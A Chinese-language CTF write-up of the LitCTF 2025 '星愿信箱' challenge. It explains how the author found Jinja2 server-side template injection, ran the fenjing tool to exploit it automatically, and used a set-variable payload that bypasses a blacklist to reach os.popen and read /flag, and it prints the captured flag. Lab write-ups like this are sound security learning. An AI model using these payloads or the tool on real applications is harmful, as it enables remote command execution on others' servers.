---
title: "[LitCTF 2025] 星愿信箱：fenjing 自动打 SSTI + set 变量拼接绕过黑名单读 /flag（4 图）"
date: 2026-12-22 10:37:00 +0800
categories: [CTF竞赛]
tags: [LitCTF 2025, SSTI, fenjing, set 变量绕过, Jinja2, NSSCTF, Writeup]
---

{% raw %}
第一周合集里的 LitCTF 2025 星愿信箱，页面把输入框 `cmd` 以 JSON POST 到根路径，响应直接塞进 `innerHTML`，后端把 `cmd` 当模板执行点。先用 fenjing 的 crack-json 自动打一遍：`python -m fenjing crack-json --url 'http://node6.anna.nssnode.cn:27625/' --json-data '{"cmd": "a"}' --key cmd --replaced-keyword-strategy ignore`，再从题解里学到用 `set` 变量分步赋值绕过黑名单：先取出 `os`、`popen`，最后 `head /flag` 拿到 `NSSCTF{023d5c3a-9635-47bb-9b30-b3853d7f0cb0}`。4 张截图完整保留前端提交逻辑、fenjing 过程与最终 flag。

## [LitCTF 2025]星愿信箱
![image-20261222103256-lot8qj5](https://toxic1-sudo.github.io/assets/posts/litctf2025-xingyuan-xinxiang-ssti-set-var-bypass/image-20261222103256-lot8qj5.png)
```
    <script>
        document.getElementById('cmdForm').addEventListener('submit', function(e) {
            e.preventDefault();
            const cmd = document.getElementById('cmdInput').value.trim();
            const output = document.getElementById('output');

            if (!cmd) {
                output.textContent = "请先写下你的愿望哦～";
                return;
            }

            output.textContent = "愿望传递中 ✨";

            fetch('/', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ cmd: cmd })
            })
            .then(res => res.text())
            .then(data => output.innerHTML = data)
            .catch(err => output.textContent = `出错啦：${err.message}`);
        });
    </script>
```
后端应该是把cmd当作执行点
我这里用的fenjing
```
  python -m fenjing crack-json --url 'http://node6.anna.nssnode.cn:27625/' --json-data '{"cmd": "a"}' --key cmd --replaced-keyword-strategy ignore
```
![image-20261222103719-jfst9jl](https://toxic1-sudo.github.io/assets/posts/litctf2025-xingyuan-xinxiang-ssti-set-var-bypass/image-20261222103719-jfst9jl.png)
![image-20261222103744-rrnhpd8](https://toxic1-sudo.github.io/assets/posts/litctf2025-xingyuan-xinxiang-ssti-set-var-bypass/image-20261222103744-rrnhpd8.png)
wp里面有一个我没见过的一个
使用set变量的方式
```
经过测试是SSTI，可以通过设置变量绕过黑名单
{% set os = (lipsum | attr('__globals__')) | attr('get')('os') %}
{% set popen = os | attr('popen') %}
{% set input_cmd = "head /flag" %}
{% set cmd = popen(input_cmd).read() %}
{% print cmd %}
```
![image-20261222103639-m2jbw9l](https://toxic1-sudo.github.io/assets/posts/litctf2025-xingyuan-xinxiang-ssti-set-var-bypass/image-20261222103639-m2jbw9l.png)
```
NSSCTF{023d5c3a-9635-47bb-9b30-b3853d7f0cb0}
```
{% endraw %}
